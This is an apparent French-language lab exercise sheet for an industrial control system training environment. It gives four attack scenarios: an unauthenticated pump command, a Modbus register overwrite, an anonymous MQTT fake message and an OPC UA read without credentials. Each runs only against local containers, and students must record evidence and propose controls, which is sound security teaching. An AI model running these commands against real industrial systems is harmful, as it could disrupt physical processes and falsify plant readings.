# Scénarios d'attaque contrôlée

Quatre exercices courts pour observer les faiblesses des protocoles du lab :
commande sans authentification, falsification Modbus, publication MQTT anonyme
et lecture OPC UA sans compte.

> **Périmètre** : ces commandes ne visent que les conteneurs locaux du lab.
> Elles ne doivent jamais être exécutées contre un système réel. Voir
> [SECURITY.md](../SECURITY.md).

Exécute-les dans l'ordre, une à la fois, et note ce que tu observes dans les
journaux (`docker compose logs -f SERVICE`, la HMI, puis `modbus.log` et
`mqtt_publish.log` dans Zeek) avant de lire la suite.

## 1. Commander la pompe sans authentification

```bash
curl -sS -X POST http://127.0.0.1:8080/api/control/pump \
  -H 'Content-Type: application/json' \
  -d '{"pump_state":1}'

sleep 3

curl -sS -X POST http://127.0.0.1:8080/api/control/pump \
  -H 'Content-Type: application/json' \
  -d '{"pump_state":0}'
```

## 2. Modifier momentanément une mesure — Modbus TCP

```bash
docker compose exec -T openplc python - <<'PY'
import time
from pymodbus.client import ModbusTcpClient

client = ModbusTcpClient("127.0.0.1", port=502)
client.connect()

def read():
    result = client.read_holding_registers(address=1, count=3, device_id=1)
    print("Registres :", result.registers if not result.isError() else result)

read()
write = client.write_register(address=1, value=999, device_id=1)
print("Écriture :", write)
read()
time.sleep(3)
read()

client.close()
PY
```

## 3. Lire ou publier un faux message — MQTT anonyme

```bash
docker compose exec mqtt mosquitto_sub \
  -h 127.0.0.1 -p 1883 -t 'usine/#' -v
```

```bash
docker compose exec mqtt mosquitto_pub \
  -h 127.0.0.1 -p 1883 \
  -t 'usine/tank_level' -m '999'
```

## 4. Lire des données OPC UA sans compte

```bash
docker compose exec -T opcua python - <<'PY'
import asyncio
from asyncua import Client

async def main():
    async with Client("opc.tcp://127.0.0.1:4840/usine") as client:
        node = client.get_node("ns=2;s=tank_level")
        print("tank_level =", await node.read_value())

asyncio.run(main())
PY
```

## À rendre

Pour chaque scénario : la commande exécutée, la preuve observée (journal,
capture, valeur lue), la contre-hypothèse qui expliquerait le même symptôme
sans attaque, et le contrôle qui l'empêcherait.
